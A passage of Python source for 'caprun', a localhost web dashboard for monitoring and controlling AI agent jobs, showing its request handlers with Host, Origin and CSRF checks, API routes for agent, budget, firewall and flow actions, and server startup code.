                self._reject(HTTPStatus.BAD_REQUEST, "Missing Host header", is_api=is_api)
                return False
            if host not in allowed_hosts:
                self._reject(HTTPStatus.FORBIDDEN, "Forbidden Host header", is_api=is_api)
                return False
            fetch_site = (self.headers.get("Sec-Fetch-Site") or "").strip().lower()
            if fetch_site == "cross-site":
                self._reject(HTTPStatus.FORBIDDEN, "Cross-site requests blocked", is_api=is_api)
                return False
            origin = (self.headers.get("Origin") or "").strip().lower()
            if origin and origin not in allowed_origins:
                self._reject(HTTPStatus.FORBIDDEN, "Forbidden Origin header", is_api=is_api)
                return False
            if require_csrf:
                if fetch_site and fetch_site != "same-origin":
                    self._reject(HTTPStatus.FORBIDDEN, "Same-origin required", is_api=is_api)
                    return False
                hdr_tok = (self.headers.get("X-Caprun-Token") or "").strip()
                if not hdr_tok or not hmac.compare_digest(hdr_tok, csrf_token):
                    self._reject(HTTPStatus.FORBIDDEN, "Invalid session token", is_api=is_api)
                    return False
            return True

        def _send_json(self, status: int, data: Any) -> None:
            body = json.dumps(data, ensure_ascii=False).encode("utf-8")
            self.send_response(status)
            self.send_header("Content-Type", "application/json; charset=utf-8")
            self.send_header("Content-Length", str(len(body)))
            self.send_header("Cache-Control", "no-store")
            self.send_header("X-Content-Type-Options", "nosniff")
            self.send_header("X-Caprun-Server", "1")
            self.end_headers()
            self.wfile.write(body)

        def do_POST(self) -> None:
            if not self._validate_request_security(require_csrf=(not read_only), is_api=True):
                return
            if read_only:
                self._send_json(HTTPStatus.METHOD_NOT_ALLOWED, {"ok": False, "error": "Read-only UI"})
                return
            parsed = urllib.parse.urlparse(self.path)
            allowed_post = {
                "/api/action/cancel",
                "/api/action/demo",
                "/api/action/retry",
                "/api/action/queue",
                "/api/action/budget",
                "/api/action/agent",
                "/api/action/focus_agent",
                "/api/action/open_folder",
                "/api/action/launch_agent",
                "/api/action/pick_folder",
                "/api/action/setup_hook",
                "/api/action/install_app",
                "/api/action/target_add",
                "/api/action/target_remove",
                "/api/action/gc",
                "/api/action/shield_demo",
                "/api/action/shield_policy",
                "/api/action/shield_clear",
                "/api/action/scan_repo",
                "/api/action/guard_policy",
                "/api/action/guard_demo",
                "/api/action/save_note",
                "/api/action/open_inventory_folder",
                "/api/action/scan_inventory_models",
                "/api/action/scan_extensions",
                "/api/action/firewall_preview",
                "/api/action/cleanup_idle",
                "/api/action/flow_save",
                "/api/action/flow_delete",
                "/api/action/flow_run",
                "/api/action/flow_cancel",
                "/api/action/llm_protect",
            }
            if parsed.path not in allowed_post:
                self._send_json(HTTPStatus.NOT_FOUND, {"ok": False, "error": "Not found"})
                return
            if self.headers.get("Transfer-Encoding"):
                self._send_json(HTTPStatus.BAD_REQUEST, {"ok": False, "error": "Transfer-Encoding not supported"})
                return
            try:
                clen = int(self.headers.get("Content-Length") or "0")
            except ValueError:
                clen = 0
            max_body = 131072 if parsed.path == "/api/action/flow_save" else 16384
            if clen < 0 or clen > max_body:
                self._send_json(HTTPStatus.BAD_REQUEST, {"ok": False, "error": "Invalid Content-Length"})
                return
            raw = self.rfile.read(clen) if clen > 0 else b"{}"
            try:
                payload = json.loads(raw.decode("utf-8"))
                if not isinstance(payload, dict):
                    raise ValueError("expected JSON object")
            except ValueError:
                self._send_json(HTTPStatus.BAD_REQUEST, {"ok": False, "error": "Invalid JSON body"})
                return

            if parsed.path == "/api/action/cancel":
                target = str(payload.get("target") or "").strip()
                job_id = str(payload.get("job_id") or "").strip()
                if not target or not job_id:
                    self._send_json(HTTPStatus.BAD_REQUEST, {"ok": False, "error": "Missing target or job_id"})
                    return
                res = hub.cancel_job(target, job_id)
                self._send_json(HTTPStatus.OK if res.get("ok") else HTTPStatus.BAD_REQUEST, res)
                return

            if parsed.path == "/api/action/demo":
                target = str(payload.get("target") or "").strip()
                res = hub.launch_oom_demo(target)
                self._send_json(HTTPStatus.OK if res.get("ok") else HTTPStatus.BAD_REQUEST, res)
                return

            if parsed.path == "/api/action/retry":
                target = str(payload.get("target") or "").strip()
                job_id = str(payload.get("job_id") or "").strip()
                if not target or not job_id:
                    self._send_json(HTTPStatus.BAD_REQUEST, {"ok": False, "error": "Missing target or job_id"})
                    return
                try:
                    mult = float(payload.get("mem_multiplier", 2.0))
                except (TypeError, ValueError):
                    mult = 2.0
                res = hub.retry_job(target, job_id, mem_multiplier=mult)
                self._send_json(HTTPStatus.OK if res.get("ok") else HTTPStatus.BAD_REQUEST, res)
                return

            if parsed.path == "/api/action/queue":
                target = str(payload.get("target") or "").strip()
                if not target:
                    self._send_json(HTTPStatus.BAD_REQUEST, {"ok": False, "error": "Missing target"})
                    return
                res = hub.set_queue_paused(target, paused=bool(payload.get("paused", False)))
                self._send_json(HTTPStatus.OK if res.get("ok") else HTTPStatus.BAD_REQUEST, res)
                return

            if parsed.path == "/api/action/budget":
                target = str(payload.get("target") or "").strip()
                if not target:
                    self._send_json(HTTPStatus.BAD_REQUEST, {"ok": False, "error": "Missing target"})
                    return
                raw_cpu = payload.get("max_cpu")
                max_cpu: Optional[int] = None
                if raw_cpu is not None and str(raw_cpu).strip() != "":
                    try:
                        max_cpu = int(raw_cpu)
                    except (TypeError, ValueError):
                        self._send_json(HTTPStatus.BAD_REQUEST, {"ok": False, "error": "Invalid max_cpu"})
                        return
                ram_res = payload.get("ram_reserve")
                res = hub.set_budget(
                    target,
                    max_cpu=max_cpu,
                    ram_reserve=str(ram_res) if ram_res is not None else None,
                )
                self._send_json(HTTPStatus.OK if res.get("ok") else HTTPStatus.BAD_REQUEST, res)
                return

            if parsed.path == "/api/action/agent":
                target = str(payload.get("target") or "").strip()
                op = str(payload.get("op") or "").strip().lower()
                try:
                    pid = int(payload.get("pid") or 0)
                    child_pid = int(payload.get("child_pid") or 0)
                except (TypeError, ValueError):
                    self._send_json(HTTPStatus.BAD_REQUEST, {"ok": False, "error": "Invalid pid"})
                    return
                if not target or not op or pid <= 1:
                    self._send_json(HTTPStatus.BAD_REQUEST, {"ok": False, "error": "Missing target, op, or pid"})
                    return
                res = hub.control_agent(
                    target,
                    op=op,
                    pid=pid,
                    proc_start_time=str(payload.get("proc_start_time") or ""),
                    child_pid=child_pid,
                )
                self._send_json(HTTPStatus.OK if res.get("ok") else HTTPStatus.BAD_REQUEST, res)
                return

            if parsed.path == "/api/action/focus_agent":
                target = str(payload.get("target") or "local").strip()
                try:
                    pid = int(payload.get("pid") or 0)
                except (TypeError, ValueError):
                    self._send_json(HTTPStatus.BAD_REQUEST, {"ok": False, "error": "Invalid pid"})
                    return
                res = hub.focus_agent(
                    target,
                    pid=pid,
                    proc_start_time=str(payload.get("proc_start_time") or ""),
                )
                self._send_json(HTTPStatus.OK if res.get("ok") else HTTPStatus.BAD_REQUEST, res)
                return

            if parsed.path == "/api/action/open_folder":
                target = str(payload.get("target") or "local").strip()
                try:
                    pid = int(payload.get("pid") or 0)
                except (TypeError, ValueError):
                    self._send_json(HTTPStatus.BAD_REQUEST, {"ok": False, "error": "Invalid pid"})
                    return
                res = hub.open_folder(
                    target,
                    pid=pid,
                    proc_start_time=str(payload.get("proc_start_time") or ""),
                )
                self._send_json(HTTPStatus.OK if res.get("ok") else HTTPStatus.BAD_REQUEST, res)
                return

            if parsed.path == "/api/action/launch_agent":
                target = str(payload.get("target") or "local").strip()
                agent_key = str(payload.get("agent") or "").strip()
                folder = str(payload.get("folder") or "").strip()
                if not agent_key:
                    self._send_json(HTTPStatus.BAD_REQUEST, {"ok": False, "error": "Missing agent"})
                    return
                res = hub.launch_agent_on_target(target, agent_key=agent_key, folder=folder)
                self._send_json(HTTPStatus.OK if res.get("ok") else HTTPStatus.BAD_REQUEST, res)
                return

            if parsed.path == "/api/action/pick_folder":
                init_dir = str(payload.get("initial_dir") or "").strip()
                res = pick_local_folder(init_dir)
                self._send_json(HTTPStatus.OK if res.get("ok") else HTTPStatus.BAD_REQUEST, res)
                return

            if parsed.path == "/api/action/setup_hook":
                enabled = bool(payload.get("enabled", True))
                ok, msg = install_claude_hook() if enabled else remove_claude_hook()
                res = {
                    "ok": ok,
                    "message": msg,
                    "claude_hook_installed": is_claude_hook_installed(),
                }
                self._send_json(HTTPStatus.OK if ok else HTTPStatus.BAD_REQUEST, res)
                return

            if parsed.path == "/api/action/install_app":
                enabled = bool(payload.get("enabled", True))
                also_desktop = bool(payload.get("desktop", False))
                ok, msg = install_app_launcher(also_desktop=also_desktop) if enabled else uninstall_app_launcher()
                res = {
                    "ok": ok,
                    "message": msg,
                    "app_launcher": get_app_launcher_status(),
                }
                self._send_json(HTTPStatus.OK if ok else HTTPStatus.BAD_REQUEST, res)
                return

            if parsed.path == "/api/action/target_add":
                alias = str(payload.get("alias") or "").strip()
                target = str(payload.get("target") or "").strip()
                if not target:
                    self._send_json(HTTPStatus.BAD_REQUEST, {"ok": False, "error": "Missing target"})
                    return
                res = hub.add_target(alias, target, persist=True)
                self._send_json(HTTPStatus.OK if res.get("ok") else HTTPStatus.BAD_REQUEST, res)
                return

            if parsed.path == "/api/action/target_remove":
                alias = str(payload.get("alias") or "").strip()
                if not alias:
                    self._send_json(HTTPStatus.BAD_REQUEST, {"ok": False, "error": "Missing alias"})
                    return
                res = hub.remove_target(alias, persist=True)
                self._send_json(HTTPStatus.OK if res.get("ok") else HTTPStatus.BAD_REQUEST, res)
                return

            if parsed.path == "/api/action/gc":
                target = str(payload.get("target") or "").strip()
                if not target:
                    self._send_json(HTTPStatus.BAD_REQUEST, {"ok": False, "error": "Missing target"})
                    return
                try:
                    days = max(0.0, float(payload.get("days", 0.0)))
                except (TypeError, ValueError):
                    days = 0.0
                clean_slots = bool(payload.get("clean_slots", False))
                res = hub.run_gc(target, days=days, clean_slots=clean_slots)
                self._send_json(HTTPStatus.OK if res.get("ok") else HTTPStatus.BAD_REQUEST, res)
                return

            if parsed.path == "/api/action/shield_demo":
                target = str(payload.get("target") or "").strip()
                res = hub.launch_shield_demo(target)
                self._send_json(HTTPStatus.OK if res.get("ok") else HTTPStatus.BAD_REQUEST, res)
                return

            if parsed.path == "/api/action/shield_policy":
                target = str(payload.get("target") or "").strip()
                if not target:
                    self._send_json(HTTPStatus.BAD_REQUEST, {"ok": False, "error": "Missing target"})
                    return
                enabled = payload.get("enabled")
                net_pol = payload.get("net_policy")
                allow_hosts = payload.get("allow_hosts")
                strict_allow = payload.get("strict_allowlist")
                iso_no_gpu = payload.get("isolate_no_gpu")
                if allow_hosts is not None and not isinstance(allow_hosts, list):
                    self._send_json(HTTPStatus.BAD_REQUEST, {"ok": False, "error": "allow_hosts must be a list"})
                    return
                res = hub.set_shield_policy(
                    target,
                    enabled=bool(enabled) if enabled is not None else None,
                    net_policy=str(net_pol) if net_pol is not None else None,
                    allow_hosts=allow_hosts,
                    strict_allowlist=bool(strict_allow) if strict_allow is not None else None,
                    isolate_no_gpu=bool(iso_no_gpu) if iso_no_gpu is not None else None,
                )
                self._send_json(HTTPStatus.OK if res.get("ok") else HTTPStatus.BAD_REQUEST, res)
                return

            if parsed.path == "/api/action/shield_clear":
                target = str(payload.get("target") or "").strip()
                if not target:
                    self._send_json(HTTPStatus.BAD_REQUEST, {"ok": False, "error": "Missing target"})
                    return
                res = hub.clear_security_events(target)
                self._send_json(HTTPStatus.OK if res.get("ok") else HTTPStatus.BAD_REQUEST, res)
                return

            if parsed.path == "/api/action/scan_repo":
                scan_path = str(payload.get("path") or "").strip()
                if not scan_path:
                    self._send_json(HTTPStatus.BAD_REQUEST, {"ok": False, "error": "Missing folder path"})
                    return
                res = scan_directory(scan_path, include_code_audit=bool(payload.get("audit", False)))
                self._send_json(HTTPStatus.OK if res.get("ok") else HTTPStatus.BAD_REQUEST, res)
                return

            if parsed.path == "/api/action/guard_demo":
                target = str(payload.get("target") or "").strip()
                res = hub.launch_loop_demo(target)
                self._send_json(HTTPStatus.OK if res.get("ok") else HTTPStatus.BAD_REQUEST, res)
                return

            if parsed.path == "/api/action/guard_policy":
                target = str(payload.get("target") or "").strip()
                if not target:
                    self._send_json(HTTPStatus.BAD_REQUEST, {"ok": False, "error": "Missing target"})
                    return
                try:
                    s_usd = float(payload["session_cost_usd"]) if payload.get("session_cost_usd") is not None else None
                    h_usd = float(payload["hourly_cost_usd"]) if payload.get("hourly_cost_usd") is not None else None
                    m_rep = int(payload["max_repeat_cmd"]) if payload.get("max_repeat_cmd") is not None else None
                    m_rpm = int(payload["max_llm_rpm"]) if payload.get("max_llm_rpm") is not None else None
                    m_out = int(payload["max_output_repeat"]) if payload.get("max_output_repeat") is not None else None
                    m_err = int(payload["max_error_repeat"]) if payload.get("max_error_repeat") is not None else None
                    m_thr = int(payload["edit_thrash_revisits"]) if payload.get("edit_thrash_revisits") is not None else None
                except (TypeError, ValueError):
                    self._send_json(HTTPStatus.BAD_REQUEST, {"ok": False, "error": "Invalid numeric guard threshold"})
                    return
                res = hub.set_guard_policy(
                    target,
                    enabled=bool(payload["enabled"]) if payload.get("enabled") is not None else None,
                    auto_pause=bool(payload["auto_pause"]) if payload.get("auto_pause") is not None else None,
                    session_cost_usd=s_usd,
                    hourly_cost_usd=h_usd,
                    max_repeat_cmd=m_rep,
                    max_llm_rpm=m_rpm,
                    max_output_repeat=m_out,
                    max_error_repeat=m_err,
                    edit_thrash_revisits=m_thr,
                )
                self._send_json(HTTPStatus.OK if res.get("ok") else HTTPStatus.BAD_REQUEST, res)
                return

            if parsed.path == "/api/action/save_note":
                key = str(payload.get("key") or "").strip()
                note = str(payload.get("note") or "")
                res = save_workspace_note(key, note, state_dir=hub.state_dir)
                self._send_json(HTTPStatus.OK if res.get("ok") else HTTPStatus.BAD_REQUEST, res)
                return

            if parsed.path == "/api/action/open_inventory_folder":
                key = str(payload.get("key") or "").strip()
                res = open_inventory_folder(key)
                self._send_json(HTTPStatus.OK if res.get("ok") else HTTPStatus.BAD_REQUEST, res)
                return

            if parsed.path == "/api/action/scan_inventory_models":
                key = str(payload.get("key") or "all").strip() or "all"
                res = scan_inventory_models(key)
                self._send_json(HTTPStatus.OK if res.get("ok") else HTTPStatus.BAD_REQUEST, res)
                return

            if parsed.path == "/api/action/scan_extensions":
                res = scan_inventory_extensions()
                self._send_json(HTTPStatus.OK if res.get("ok") else HTTPStatus.BAD_REQUEST, res)
                return

            if parsed.path == "/api/action/firewall_preview":
                act = str(payload.get("action") or "enable").strip().lower()
                raw_doms = payload.get("block_domains")
                raw_ips = payload.get("block_ips")
                if raw_doms is not None and not isinstance(raw_doms, list):
                    self._send_json(HTTPStatus.BAD_REQUEST, {"ok": False, "error": "block_domains must be a list"})
                    return
                if raw_ips is not None and not isinstance(raw_ips, list):
                    self._send_json(HTTPStatus.BAD_REQUEST, {"ok": False, "error": "block_ips must be a list"})
                    return
                try:
                    plan = build_permission_plan(
                        act,
                        block_domains=[str(x) for x in (raw_doms or ())[:32]],
                        block_ips=[str(x) for x in (raw_ips or ())[:32]],
                        include_exfil_sinks=bool(payload.get("include_exfil_sinks", False)),
                        block_mining_ports=bool(payload.get("block_mining_ports", True)),
                        hosts_only=bool(payload.get("hosts_only", False)),
                        app_path=str(payload.get("app_path") or ""),
                    )
                except ValueError as exc:
                    self._send_json(HTTPStatus.BAD_REQUEST, {"ok": False, "error": str(exc)})
                    return
                self._send_json(HTTPStatus.OK, plan)
                return

            if parsed.path == "/api/action/cleanup_idle":
                op = str(payload.get("op") or "pause").strip().lower()
                if op not in ("pause", "terminate"):
                    self._send_json(HTTPStatus.BAD_REQUEST, {"ok": False, "error": "op must be pause or terminate"})
                    return
                items = payload.get("items")
                if not isinstance(items, list) or not items:
                    self._send_json(HTTPStatus.BAD_REQUEST, {"ok": False, "error": "Missing idle items list"})
                    return
                succeeded: List[Dict[str, Any]] = []
                failed: List[Dict[str, Any]] = []
                for entry in items[:32]:
                    if not isinstance(entry, dict):
                        continue
                    tgt = str(entry.get("target") or payload.get("target") or "local").strip()
                    try:
                        pid = int(entry.get("pid") or 0)
                    except (TypeError, ValueError):
                        continue
                    if pid <= 1:
                        continue
                    pst = str(entry.get("proc_start_time") or "")
                    r_one = hub.control_agent(tgt, op=op, pid=pid, proc_start_time=pst, only_if_idle=True)
                    if r_one.get("ok"):
                        succeeded.append({"target": tgt, "pid": pid})
                    else:
                        failed.append({"target": tgt, "pid": pid, "error": str(r_one.get("error") or "failed")})
                self._send_json(
                    HTTPStatus.OK if succeeded else HTTPStatus.BAD_REQUEST,
                    {
                        "ok": bool(succeeded),
                        "op": op,
                        "count": len(succeeded),
                        "succeeded": succeeded,
                        "failed": failed,
                        "error": "" if succeeded else (failed[0]["error"] if failed else "No eligible idle agents"),
                    },
                )
                return

            if parsed.path == "/api/action/flow_save":
                raw_flow = payload.get("flow") if isinstance(payload.get("flow"), dict) else payload
                res = hub.flow_manager.save_flow(raw_flow)
                self._send_json(HTTPStatus.OK if res.get("ok") else HTTPStatus.BAD_REQUEST, res)
                return

            if parsed.path == "/api/action/flow_delete":
                fid = str(payload.get("flow_id") or "").strip()
                res = hub.flow_manager.delete_flow(fid)
                self._send_json(HTTPStatus.OK if res.get("ok") else HTTPStatus.BAD_REQUEST, res)
                return

            if parsed.path == "/api/action/flow_run":
                fid = str(payload.get("flow_id") or "").strip()
                res = hub.flow_manager.start_run(fid)
                self._send_json(HTTPStatus.OK if res.get("ok") else HTTPStatus.BAD_REQUEST, res)
                return

            if parsed.path == "/api/action/flow_cancel":
                rid = str(payload.get("run_id") or "").strip()
                res = hub.flow_manager.cancel_run(rid)
                self._send_json(HTTPStatus.OK if res.get("ok") else HTTPStatus.BAD_REQUEST, res)
                return

            if parsed.path == "/api/action/llm_protect":
                llm_key = str(payload.get("key") or "").strip()
                prot = bool(payload.get("protected", True))
                res = hub.flow_manager.set_llm_protected(llm_key, prot)
                self._send_json(HTTPStatus.OK if res.get("ok") else HTTPStatus.BAD_REQUEST, res)
                return

        def do_PUT(self) -> None:
            self.send_error(HTTPStatus.METHOD_NOT_ALLOWED, "Method not allowed")

        def do_DELETE(self) -> None:
            self.send_error(HTTPStatus.METHOD_NOT_ALLOWED, "Method not allowed")

        def do_PATCH(self) -> None:
            self.send_error(HTTPStatus.METHOD_NOT_ALLOWED, "Method not allowed")

        def do_GET(self) -> None:
            parsed = urllib.parse.urlparse(self.path)
            is_api = parsed.path.startswith("/api/")
            if not self._validate_request_security(is_api=is_api):
                return
            if parsed.path == "/":
                qs = urllib.parse.parse_qs(parsed.query)
                q_tok = (qs.get("token") or [""])[0].strip()
                if q_tok and hmac.compare_digest(q_tok, csrf_token):
                    self.send_response(HTTPStatus.FOUND)
                    self.send_header("Location", "/")
                    self.send_header(
                        "Set-Cookie",
                        f"{cookie_name}={cookie_secret}; HttpOnly; SameSite=Strict; Path=/",
                    )
                    self.send_header("Cache-Control", "no-store")
                    self.send_header("Referrer-Policy", "no-referrer")
                    self.send_header("X-Content-Type-Options", "nosniff")
                    self.send_header("X-Caprun-Server", "1")
                    self.send_header("Content-Length", "0")
                    self.end_headers()
                    return
                if not self._is_authenticated():
                    unauth = (
                        "<!DOCTYPE html><html><head><meta charset='utf-8'><title>caprun — Sign in required</title></head>"
                        "<body>"
                        "<h2>caprun — Local session token required</h2>"
                        "<p>Open the startup URL printed by <code>caprun ui</code> (with <code>?token=...</code>) "
                        "or click the <strong>caprun</strong> desktop app icon.</p>"
                        "</body></html>"
                    ).encode("utf-8")
                    self.send_response(HTTPStatus.UNAUTHORIZED)
                    self.send_header("Content-Type", "text/html; charset=utf-8")
                    self.send_header("Content-Length", str(len(unauth)))
                    self.send_header("Cache-Control", "no-store")
                    self.send_header("X-Content-Type-Options", "nosniff")
                    self.send_header("X-Caprun-Server", "1")
                    self.end_headers()
                    self.wfile.write(unauth)
                    return

                nonce = secrets.token_urlsafe(16)
                html = (
                    UI_HTML.replace("__CSP_NONCE__", nonce)
                    .replace("__CAPRUN_TOKEN__", "" if read_only else csrf_token)
                    .replace("__CAPRUN_READONLY__", "1" if read_only else "0")
                )
                body = html.encode("utf-8")
                self.send_response(HTTPStatus.OK)
                self.send_header("Content-Type", "text/html; charset=utf-8")
                self.send_header("Content-Length", str(len(body)))
                self.send_header("Cache-Control", "no-store")
                self.send_header("Referrer-Policy", "no-referrer")
                self.send_header("X-Content-Type-Options", "nosniff")
                self.send_header("X-Caprun-Server", "1")
                self.send_header(
                    "Content-Security-Policy",
                    (
                        f"default-src 'self'; script-src 'nonce-{nonce}'; "
                        f"style-src 'nonce-{nonce}'; frame-ancestors 'none'; base-uri 'none'; form-action 'none'"
                    ),
                )
                self.end_headers()
                self.wfile.write(body)
                return

            if is_api and not self._is_authenticated():
                self._send_json(
                    HTTPStatus.UNAUTHORIZED,
                    {"ok": False, "error": "Unauthorized — reload from the caprun startup URL or desktop app icon."},
                )
                return

            if parsed.path == "/api/snapshot":
                self._send_json(HTTPStatus.OK, hub.snapshot_payload())
                return

            if parsed.path == "/api/logs":
                qs = urllib.parse.parse_qs(parsed.query)
                target = (qs.get("target") or [""])[0]
                job_id = (qs.get("job_id") or [""])[0]
                res = hub.fetch_log_tail(target, job_id)
                self._send_json(HTTPStatus.OK, res)
                return

            if parsed.path == "/api/setup/status":
                status = get_setup_status()
                status["live_targets"] = [{"alias": a, "uri": u} for a, u in hub.list_targets()]
                status["read_only"] = read_only
                self._send_json(HTTPStatus.OK, status)
                return

            if parsed.path == "/api/inventory":
                qs = urllib.parse.parse_qs(parsed.query)
                force = (qs.get("refresh") or ["0"])[0] in ("1", "true", "yes")
                inv = scan_ai_inventory(force=force)
                if read_only:
                    inv = dict(inv)
                    inv["storage"] = [dict(x, can_open=False) for x in (inv.get("storage") or [])]
                self._send_json(HTTPStatus.OK, inv)
                return

            if parsed.path == "/api/notes":
                self._send_json(HTTPStatus.OK, {"ok": True, "notes": load_workspace_notes(state_dir=hub.state_dir)})
                return

            if parsed.path == "/api/flows":
                self._send_json(HTTPStatus.OK, hub.flow_manager.get_state_payload())
                return

            if parsed.path == "/api/firewall":
                self._send_json(
                    HTTPStatus.OK,
                    {
                        "ok": True,
                        "status": get_firewall_status(state_dir=hub.state_dir),
                        "enable_plan": build_permission_plan("enable"),
                        "disable_plan": build_permission_plan("disable"),
                    },
                )
                return

            if parsed.path == "/api/launch/options":
                if read_only:
                    self._send_json(HTTPStatus.METHOD_NOT_ALLOWED, {"ok": False, "error": "Read-only UI"})
                    return
                qs = urllib.parse.parse_qs(parsed.query)
                target = (qs.get("target") or ["local"])[0]
                res = hub.probe_launch_options(target)
                res["read_only"] = read_only
                self._send_json(HTTPStatus.OK if res.get("ok") else HTTPStatus.BAD_REQUEST, res)
                return

            if parsed.path == "/api/dirs":
                if read_only:
                    self._send_json(HTTPStatus.METHOD_NOT_ALLOWED, {"ok": False, "error": "Read-only UI"})
                    return
                qs = urllib.parse.parse_qs(parsed.query)
                target = (qs.get("target") or ["local"])[0]
                path = (qs.get("path") or [""])[0]
                res = hub.list_target_dirs(target, path)
                self._send_json(HTTPStatus.OK if res.get("ok") else HTTPStatus.BAD_REQUEST, res)
                return

            if parsed.path == "/api/doctor":
                qs = urllib.parse.parse_qs(parsed.query)
                target = (qs.get("target") or ["local"])[0]
                res = hub.run_doctor(target)
                self._send_json(HTTPStatus.OK if res.get("ok") else HTTPStatus.BAD_REQUEST, res)
                return

            if parsed.path == "/api/events":
                self.send_response(HTTPStatus.OK)
                self.send_header("Content-Type", "text/event-stream; charset=utf-8")
                self.send_header("Cache-Control", "no-cache")
                self.send_header("Connection", "keep-alive")
                self.send_header("X-Content-Type-Options", "nosniff")
                self.send_header("X-Caprun-Server", "1")
                self.end_headers()
                q = hub.subscribe()
                try:
                    first = json.dumps(hub.snapshot_payload(), ensure_ascii=False)
                    self.wfile.write(f"data: {first}\n\n".encode("utf-8"))
                    self.wfile.flush()
                    while True:
                        try:
                            payload = q.get(timeout=10.0)
                            msg = json.dumps(payload, ensure_ascii=False)
                            self.wfile.write(f"data: {msg}\n\n".encode("utf-8"))
                            self.wfile.flush()
                        except queue.Empty:
                            self.wfile.write(b": heartbeat\n\n")
                            self.wfile.flush()
                except (BrokenPipeError, ConnectionResetError, OSError):
                    return
                finally:
                    hub.unsubscribe(q)
                return

            self._reject(HTTPStatus.NOT_FOUND, "Not found", is_api=is_api)

    return CaprunUIHandler


class _CaprunHTTPServer(ThreadingHTTPServer):
    # On Windows, SO_REUSEADDR lets two processes bind the same port simultaneously!
    allow_reuse_address = sys.platform != "win32"
    caprun_auth_token: str = ""


def create_ui_server(
    *,
    targets: List[Tuple[str, str]],
    port: int = 7421,
    state_dir: Optional[str] = None,
    read_only: bool = False,
    auto_port: bool = False,
    custom_agents: Optional[List[Dict[str, str]]] = None,
) -> Tuple[_CaprunHTTPServer, TargetHub, int]:
    """Bind server FIRST, wire actual port into Host validator, THEN start TargetHub."""
    hub = TargetHub(targets, state_dir=state_dir, custom_agents=custom_agents)
    candidates = [port]
    if auto_port and port > 0:
        candidates.extend(range(port + 1, min(65535, port + 20)))
        candidates.append(0)
    server: Optional[_CaprunHTTPServer] = None
    last_exc: Optional[OSError] = None
    for cand in candidates:
        try:
            server = _CaprunHTTPServer(("127.0.0.1", cand), BaseHTTPRequestHandler)
            break
        except OSError as exc:
            last_exc = exc
    if server is None:
        assert last_exc is not None
        raise last_exc
    actual_port = int(server.server_address[1])
    token = secrets.token_urlsafe(32)
    server.caprun_auth_token = token
    server.RequestHandlerClass = make_handler(hub, actual_port, read_only=read_only, session_token=token)
    server.daemon_threads = True
    hub.start()
    return (server, hub, actual_port)


def run_ui_server(
    *,
    targets: List[Tuple[str, str]],
    port: int = 7421,
    state_dir: Optional[str] = None,
    open_browser: bool = True,
    read_only: bool = False,
    auto_port: bool = False,
    custom_agents: Optional[List[Dict[str, str]]] = None,
) -> int:
    try:
        server, hub, actual_port = create_ui_server(
            targets=targets,
            port=port,
            state_dir=state_dir,
            read_only=read_only,
            auto_port=auto_port,
            custom_agents=custom_agents,
        )
    except OSError as exc:
        sys.stderr.write(
            f"[caprun] could not bind 127.0.0.1:{port} ({exc}). "
            f"Is another `caprun` board already running at http://127.0.0.1:{port}? "
            f"Use `--port <other>` to run a second instance.\n"
        )
        return 1

    url = f"http://127.0.0.1:{actual_port}"
    token = server.caprun_auth_token
    auth_url = f"{url}/?token={urllib.parse.quote(token)}"
    try:
        register_live_ui(actual_port, url, auth_token=token, state_dir=state_dir)
    except OSError:
        pass
    target_desc = ", ".join(f"{a} ({u})" for a, u in targets)
    mode_tag = "read-only" if read_only else "local control enabled"
    if auto_port and port > 0 and actual_port != port:
        print(f"[caprun] Port {port} is already in use — opened on {url} instead")
    print(f"[caprun] Live Agent Board running at {auth_url}")
    print(f"[caprun] Monitoring: {target_desc} ({mode_tag}, Ctrl+C to stop)", flush=True)
    if open_browser:
        try:
            webbrowser.open(auth_url)
        except Exception:
            pass
    try:
        server.serve_forever()
    except KeyboardInterrupt:
        print("\n[caprun] Stopping live board.")
    finally:
        unregister_live_ui(state_dir=state_dir)
        hub.stop()
        server.shutdown()
        server.server_close()
    return 0
